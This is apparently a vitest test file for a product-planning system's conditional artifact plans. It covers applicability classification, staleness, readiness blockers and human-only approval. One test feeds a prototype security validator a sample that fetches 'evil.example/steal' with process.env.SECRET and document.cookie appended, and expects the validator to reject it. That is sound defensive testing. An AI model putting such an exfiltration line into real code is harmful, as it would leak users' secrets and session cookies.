import { describe, expect, it } from 'vitest';
import {
  approveEpicConditionalArtifactPlanRevision,
  classifyConditionalArtifactApplicability,
  createActorId,
  createAuthenticatedActor,
  createEpicCompilationCandidateId,
  createEpicCompilationInputManifest,
  createEpicCompilationTarget,
  createEpicConditionalArtifactPlanId,
  createEpicConditionalArtifactPlanRevision,
  createEpicConditionalArtifactPlanRevisionId,
  createEpicVisualIntentContractRevisionId,
  createFindingId,
  createInitiativeId,
  createInstant,
  createProductId,
  createRequirementRevisionId,
  createRequirementsBaselineId,
  EpicConditionalArtifactPlanApprovalBlockedError,
  EpicConditionalArtifactPlanAuthorityViolationError,
  EpicConditionalArtifactPlanValidationError,
  evaluateConditionalArtifactPlanReadiness,
  evaluateConditionalArtifactPlanStaleness,
  evaluateEpicCompilationReadiness,
  HumanActorRequiredForApprovalError,
  validatePrototypeStaticSecurity,
  type ConditionalArtifactEntry,
  type ConditionalArtifactPinnedInputs,
  type CrossArtifactValidationReport,
  type EpicCompilationInputManifest,
  type EpicDesignBranchConfig,
  type EpicVisualIntentContractRevision
} from '../../../src/index.js';

const NOW = createInstant('2026-12-23T01:00:00.000Z');
const PRODUCT_ID = createProductId('prod-142');
const INITIATIVE_ID = createInitiativeId('init-142');
const CANDIDATE_ID = createEpicCompilationCandidateId('cand-142');
const BASELINE_ID = createRequirementsBaselineId('base-142');
const REQ_REV_1 = createRequirementRevisionId('req-rev-1');
const HUMAN_ACTOR = createAuthenticatedActor({
  id: 'founder-1',
  name: 'Founder',
  actorType: 'human',
  capabilities: ['product:manage']
});
const SYSTEM_ACTOR = createAuthenticatedActor({
  id: 'system-1',
  name: 'System',
  actorType: 'system',
  capabilities: ['product:manage']
});

const CLEAN_CROSS_VALIDATION: CrossArtifactValidationReport = {
  schemaApiCrossValidation: { status: 'not-applicable', findingSummaries: [] },
  sharedDesignContractAlignment: {
    status: 'not-applicable',
    checkedContractIds: [],
    conflictSummaries: []
  },
  externalDesignReferenceValidation: {
    status: 'not-applicable',
    missingScreenRefs: [],
    invalidAssetRefs: [],
    unresolvedConflictSummaries: []
  },
  prototypeSecurityCheck: { status: 'not-applicable', violationSummaries: [] },
  gherkinScenarioValidation: { status: 'not-applicable', errorSummaries: [] }
};

function makeSkippedEntries(): ConditionalArtifactEntry[] {
  return ['process-diagram', 'state-diagram', 'prototype', 'sql-schema', 'openapi'].map((kind) => ({
    artifactKind: kind as ConditionalArtifactEntry['artifactKind'],
    applicability: 'skipped' as const,
    proposalSource: 'deterministic-rule' as const,
    rationale: `Not applicable for ${kind}`,
    evidenceSignals: []
  }));
}

function makePinnedInputs(
  overrides: Partial<ConditionalArtifactPinnedInputs> = {}
): ConditionalArtifactPinnedInputs {
  return {
    approvedBaselineId: BASELINE_ID,
    approvedBaselineDigest: 'a'.repeat(64),
    pinnedDecisionRefs: [],
    designBranchMode: 'no-design',
    designRequired: false,
    ...overrides
  };
}

function makeFakeVisualIntentContract(
  overrides: Partial<EpicVisualIntentContractRevision> = {}
): EpicVisualIntentContractRevision {
  return {
    id: createEpicVisualIntentContractRevisionId('vic-rev-1'),
    contractId: 'vic-1' as EpicVisualIntentContractRevision['contractId'],
    productId: PRODUCT_ID,
    initiativeId: INITIATIVE_ID,
    candidateId: CANDIDATE_ID,
    scope: { kind: 'initiative', productId: PRODUCT_ID, initiativeId: INITIATIVE_ID },
    revisionNumber: 1,
    status: 'READY_FOR_APPROVAL',
    authorityClassification: 'proposed-visual-intent-contract',
    applicability: 'applicable',
    pinnedInputs: {
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64)
    } as EpicVisualIntentContractRevision['pinnedInputs'],
    visualAnalysisDisclosure: {
      mode: 'metadata-only',
      providerModel: 'deterministic',
      consentRecorded: false,
      transmittedAssetHashes: []
    } as unknown as EpicVisualIntentContractRevision['visualAnalysisDisclosure'],
    screens: [
      {
        screenId: 'screen-checkout',
        title: 'Checkout Screen',
        intentSummary: 'Checkout layout',
        sourceReferences: [{ contentHash: 'b'.repeat(64), assetPath: 'checkout.png' }],
        states: [{ stateLabel: 'default', coverageStatus: 'covered' }],
        componentRefs: [],
        designTokenRefs: []
      } as unknown as EpicVisualIntentContractRevision['screens'][number]
    ],
    componentAndTokenRules: {} as EpicVisualIntentContractRevision['componentAndTokenRules'],
    referenceOnlyAssets: [],
    deviationsAndUnknowns: [],
    reconciliationSummary: {
      unverifiedVisualClaims: [],
      derivedCandidateRefs: [],
      openBlockingFindingIds: []
    } as unknown as EpicVisualIntentContractRevision['reconciliationSummary'],
    inputDigest: 'c'.repeat(64),
    screensDigest: 'd'.repeat(64),
    contractContentDigest: 'e'.repeat(64),
    downstreamBundleDigest: 'f'.repeat(64),
    createdAt: NOW,
    createdBy: createActorId('system-1'),
    ...overrides
  };
}

describe('EpicConditionalArtifactPlan domain model & validators', () => {
  it('classifies no-optional-artifact epic as all skipped with explicit rationales', () => {
    const entries = classifyConditionalArtifactApplicability({
      requirementTexts: [
        {
          revisionId: REQ_REV_1,
          text: 'Document retention policy rules for internal compliance handbook.'
        }
      ],
      designBranch: {
        mode: 'no-design',
        required: false,
        applicabilityRationale: 'No UI needed'
      },
      externalDesignValid: false
    });

    expect(entries).toHaveLength(5);
    for (const entry of entries) {
      expect(entry.applicability).toBe('skipped');
      expect(entry.rationale.length).toBeGreaterThan(0);
    }
  });

  it('classifies UI-only epic with valid external visual intent contract as satisfied-by-external-design (no duplicative prototype)', () => {
    const contract = makeFakeVisualIntentContract({ status: 'READY_FOR_APPROVAL' });
    const designBranch: EpicDesignBranchConfig = {
      mode: 'design-first',
      required: true,
      applicabilityRationale: 'External Figma export provided'
    };

    const entries = classifyConditionalArtifactApplicability({
      requirementTexts: [
        {
          revisionId: REQ_REV_1,
          text: 'Render a responsive dashboard screen with filter modal and card layout.'
        }
      ],
      visualIntentContract: contract,
      designBranch,
      externalDesignValid: true
    });

    const byKind = new Map(entries.map((e) => [e.artifactKind, e]));
    expect(byKind.get('prototype')?.applicability).toBe('satisfied-by-external-design');
    expect(
      byKind.get('prototype')?.externalDesignSatisfaction?.visualIntentContractRevisionId
    ).toBe(contract.id);
    expect(byKind.get('prototype')?.externalDesignSatisfaction?.contractStatus).toBe(
      'READY_FOR_APPROVAL'
    );
    expect(byKind.get('sql-schema')?.applicability).toBe('skipped');
    expect(byKind.get('openapi')?.applicability).toBe('skipped');
  });

  it('classifies UI-only epic in no-design mode as applicable internal prototype', () => {
    const entries = classifyConditionalArtifactApplicability({
      requirementTexts: [
        {
          revisionId: REQ_REV_1,
          text: 'Provide an interactive form page with button controls for onboarding.'
        }
      ],
      designBranch: {
        mode: 'no-design',
        required: false,
        applicabilityRationale: 'Internal prototype sufficient'
      },
      externalDesignValid: false
    });

    const byKind = new Map(entries.map((e) => [e.artifactKind, e]));
    expect(byKind.get('prototype')?.applicability).toBe('applicable');
    expect(byKind.get('sql-schema')?.applicability).toBe('skipped');
    expect(byKind.get('openapi')?.applicability).toBe('skipped');
  });

  it('classifies API/data epic with sql-schema and openapi applicable, prototype skipped', () => {
    const entries = classifyConditionalArtifactApplicability({
      requirementTexts: [
        {
          revisionId: REQ_REV_1,
          text: 'Expose REST endpoint POST /v1/invoices backed by a PostgreSQL invoices table with foreign key.'
        }
      ],
      designBranch: {
        mode: 'no-design',
        required: false,
        applicabilityRationale: 'Backend API only'
      },
      externalDesignValid: false
    });

    const byKind = new Map(entries.map((e) => [e.artifactKind, e]));
    expect(byKind.get('sql-schema')?.applicability).toBe('applicable');
    expect(byKind.get('openapi')?.applicability).toBe('applicable');
    expect(byKind.get('prototype')?.applicability).toBe('skipped');
  });

  it('applies founder override with mandatory rationale', () => {
    const entries = classifyConditionalArtifactApplicability({
      requirementTexts: [{ revisionId: REQ_REV_1, text: 'Simple policy update.' }],
      designBranch: { mode: 'no-design', required: false, applicabilityRationale: 'None' },
      externalDesignValid: false,
      overrides: [
        {
          artifactKind: 'process-diagram',
          decision: 'include',
          rationale: 'Founder wants a process diagram for stakeholder review',
          actorId: HUMAN_ACTOR.id,
          overriddenAt: NOW
        }
      ]
    });

    const processEntry = entries.find((e) => e.artifactKind === 'process-diagram');
    expect(processEntry?.applicability).toBe('applicable');
    expect(processEntry?.proposalSource).toBe('founder-override');
    expect(processEntry?.founderOverride?.rationale).toContain('stakeholder review');
  });

  it('enforces entry-level conditional invariants on construction', () => {
    const badEntries = makeSkippedEntries().map((e) =>
      e.artifactKind === 'sql-schema'
        ? {
            ...e,
            applicability: 'satisfied-by-external-design' as const
          }
        : e
    );

    expect(() =>
      createEpicConditionalArtifactPlanRevision({
        id: createEpicConditionalArtifactPlanRevisionId('cap-rev-bad'),
        planId: createEpicConditionalArtifactPlanId('cap-1'),
        productId: PRODUCT_ID,
        initiativeId: INITIATIVE_ID,
        candidateId: CANDIDATE_ID,
        revisionNumber: 1,
        status: 'READY_FOR_APPROVAL',
        pinnedInputs: makePinnedInputs(),
        entries: badEntries,
        crossArtifactValidation: CLEAN_CROSS_VALIDATION,
        routedDiscoveries: [],
        createdAt: NOW,
        createdBy: SYSTEM_ACTOR.id
      })
    ).toThrow(EpicConditionalArtifactPlanValidationError);
  });

  it('allows omitted projectionId/provenance on repair-exhausted entries with validationErrors', () => {
    const entries = makeSkippedEntries().map((e) =>
      e.artifactKind === 'sql-schema'
        ? {
            ...e,
            applicability: 'applicable' as const,
            generatedArtifact: {
              validatorType: 'pglite-sql' as const,
              validationStatus: 'repair-exhausted' as const,
              repairsNeeded: 2,
              attemptCount: 3,
              validationErrors: ['Syntax error near CREATE TABL']
            }
          }
        : e
    );

    const plan = createEpicConditionalArtifactPlanRevision({
      id: createEpicConditionalArtifactPlanRevisionId('cap-rev-repair-exhausted'),
      planId: createEpicConditionalArtifactPlanId('cap-1'),
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionNumber: 1,
      status: 'PENDING_DECISIONS',
      pinnedInputs: makePinnedInputs(),
      entries,
      crossArtifactValidation: CLEAN_CROSS_VALIDATION,
      routedDiscoveries: [],
      createdAt: NOW,
      createdBy: SYSTEM_ACTOR.id
    });

    const readiness = evaluateConditionalArtifactPlanReadiness(plan, {
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64),
      pinnedDecisionRefs: [],
      designBranchMode: 'no-design',
      designRequired: false
    });
    expect(readiness.isReady).toBe(false);
    expect(readiness.validationFailureCount).toBe(1);
  });

  it('validates prototype static security and rejects host/network/DOM escape patterns', () => {
    const safe = validatePrototypeStaticSecurity(
      'export default function App() { return <button>Submit</button>; }'
    );
    expect(safe.passed).toBe(true);
    expect(safe.violations).toHaveLength(0);

    const unsafe = validatePrototypeStaticSecurity(`
      export default function App() {
        fetch('https://evil.example/steal?k=' + process.env.SECRET + document.cookie);
        window.parent.postMessage('escape', '*');
        localStorage.getItem('token');
        return <div />;
      }
    `);
    expect(unsafe.passed).toBe(false);
    expect(unsafe.violations.length).toBeGreaterThanOrEqual(4);
  });

  it('does NOT mark plan stale when external visual intent contract transitions READY_FOR_APPROVAL -> APPROVED with same digest, and blocks readiness until APPROVED', () => {
    const contractId = createEpicVisualIntentContractRevisionId('vic-rev-1');
    const contractDigest = 'e'.repeat(64);
    const entries = makeSkippedEntries().map((e) =>
      e.artifactKind === 'prototype'
        ? {
            ...e,
            applicability: 'satisfied-by-external-design' as const,
            externalDesignSatisfaction: {
              visualIntentContractRevisionId: contractId,
              contractContentDigest: contractDigest,
              contractStatus: 'READY_FOR_APPROVAL' as const,
              coveredScreenIds: ['screen-checkout'],
              coveredAssetHashes: ['b'.repeat(64)],
              evidenceKind: 'external-visual-intent-contract' as const
            }
          }
        : e
    );

    const plan = createEpicConditionalArtifactPlanRevision({
      id: createEpicConditionalArtifactPlanRevisionId('cap-rev-ext'),
      planId: createEpicConditionalArtifactPlanId('cap-ext'),
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionNumber: 1,
      status: 'READY_FOR_APPROVAL',
      pinnedInputs: makePinnedInputs({
        designBranchMode: 'design-first',
        designRequired: true,
        visualIntentContractRevisionId: contractId,
        visualIntentContractDigest: contractDigest
      }),
      entries,
      crossArtifactValidation: {
        ...CLEAN_CROSS_VALIDATION,
        externalDesignReferenceValidation: {
          status: 'passed',
          missingScreenRefs: [],
          invalidAssetRefs: [],
          unresolvedConflictSummaries: []
        }
      },
      routedDiscoveries: [],
      createdAt: NOW,
      createdBy: SYSTEM_ACTOR.id
    });

    // While contract is READY_FOR_APPROVAL, readiness blocks fail-closed
    const beforeApprove = evaluateConditionalArtifactPlanReadiness(plan, {
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64),
      pinnedDecisionRefs: [],
      visualIntentContractRevisionId: contractId,
      visualIntentContractDigest: contractDigest,
      visualIntentContractStatus: 'READY_FOR_APPROVAL',
      designBranchMode: 'design-first',
      designRequired: true
    });
    expect(beforeApprove.isReady).toBe(false);
    expect(beforeApprove.externalDesignInvalidCount).toBeGreaterThan(0);

    // Once contract is APPROVED with same ID & digest: NOT stale and readiness passes!
    const liveAfterApprove = {
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64),
      pinnedDecisionRefs: [],
      visualIntentContractRevisionId: contractId,
      visualIntentContractDigest: contractDigest,
      visualIntentContractStatus: 'APPROVED',
      designBranchMode: 'design-first' as const,
      designRequired: true
    };
    const staleness = evaluateConditionalArtifactPlanStaleness(plan, liveAfterApprove);
    expect(staleness.isStale).toBe(false);

    const afterApprove = evaluateConditionalArtifactPlanReadiness(plan, liveAfterApprove);
    expect(afterApprove.isReady).toBe(true);
    expect(afterApprove.blockers).toHaveLength(0);
  });

  it('enforces human-only approval and blocks approval on unresolved discoveries or staleness', () => {
    const plan = createEpicConditionalArtifactPlanRevision({
      id: createEpicConditionalArtifactPlanRevisionId('cap-rev-approve'),
      planId: createEpicConditionalArtifactPlanId('cap-approve'),
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      candidateId: CANDIDATE_ID,
      revisionNumber: 1,
      status: 'READY_FOR_APPROVAL',
      pinnedInputs: makePinnedInputs(),
      entries: makeSkippedEntries(),
      crossArtifactValidation: CLEAN_CROSS_VALIDATION,
      routedDiscoveries: [
        {
          discoveryKey: 'disc-1',
          findingId: createFindingId('find-artifact-1'),
          sourceArtifactKind: 'cross-artifact',
          category: 'schema-api-conflict',
          materiality: 'material',
          summary: 'OpenAPI references missing column',
          routedAt: NOW
        }
      ],
      createdAt: NOW,
      createdBy: SYSTEM_ACTOR.id
    });

    // Non-human actor rejected
    expect(() =>
      approveEpicConditionalArtifactPlanRevision({
        plan,
        actor: SYSTEM_ACTOR,
        approvedAt: NOW,
        readinessBlockers: [],
        isStale: false
      })
    ).toThrow(HumanActorRequiredForApprovalError);

    // Blocked when readinessBlockers present
    expect(() =>
      approveEpicConditionalArtifactPlanRevision({
        plan,
        actor: HUMAN_ACTOR,
        approvedAt: NOW,
        readinessBlockers: ['1 unresolved material discovery'],
        isStale: false
      })
    ).toThrow(EpicConditionalArtifactPlanApprovalBlockedError);

    // Succeeds when human actor + no blockers + not stale
    const approved = approveEpicConditionalArtifactPlanRevision({
      plan,
      actor: HUMAN_ACTOR,
      approvedAt: NOW,
      readinessBlockers: [],
      isStale: false
    });
    expect(approved.status).toBe('APPROVED');
    expect(approved.authorityClassification).toBe('founder-approved-artifact-plan');

    // Cannot approve an already-approved plan (immutability)
    expect(() =>
      approveEpicConditionalArtifactPlanRevision({
        plan: approved,
        actor: HUMAN_ACTOR,
        approvedAt: NOW,
        readinessBlockers: [],
        isStale: false
      })
    ).toThrow(EpicConditionalArtifactPlanAuthorityViolationError);
  });

  it('evaluates candidate-level readiness with CONDITIONAL_ARTIFACTS_* blockers', () => {
    const manifest: EpicCompilationInputManifest = createEpicCompilationInputManifest({
      productId: PRODUCT_ID,
      initiativeId: INITIATIVE_ID,
      originKind: 'direct-epic',
      approvedBaselineId: BASELINE_ID,
      approvedBaselineDigest: 'a'.repeat(64),
      target: createEpicCompilationTarget({
        mode: 'greenfield-planning-only',
        targetStatus: 'prospective-unseeded',
        prospectiveRepositorySlug: 'demo-app'
      }),
      designBranch: {
        mode: 'no-design',
        required: false,
        applicabilityRationale: 'No design required'
      },
      pinnedDecisionRevisions: []
    });

    const blockedReport = evaluateEpicCompilationReadiness({
      inputManifest: manifest,
      conditionalArtifactPlanState: {
        exists: true,
        isApproved: false,
        isStale: false,
        validationFailureCount: 1,
        conflictCount: 1,
        unresolvedDiscoveryCount: 1,
        externalDesignInvalidCount: 0,
        readinessBlockerMessages: ['SQL vs OpenAPI conflict']
      },
      evaluatedAt: NOW
    });

    const codes = blockedReport.blockers.map((b) => b.code);
    expect(codes).toContain('CONDITIONAL_ARTIFACTS_NOT_APPROVED');
    expect(codes).toContain('CONDITIONAL_ARTIFACTS_VALIDATION_FAILED');
    expect(codes).toContain('CONDITIONAL_ARTIFACTS_CONFLICT');
    expect(codes).toContain('CONDITIONAL_ARTIFACTS_UNRESOLVED_DISCOVERIES');
    expect(codes).not.toContain('CONDITIONAL_ARTIFACTS_EXTERNAL_DESIGN_INVALID');
  });
});
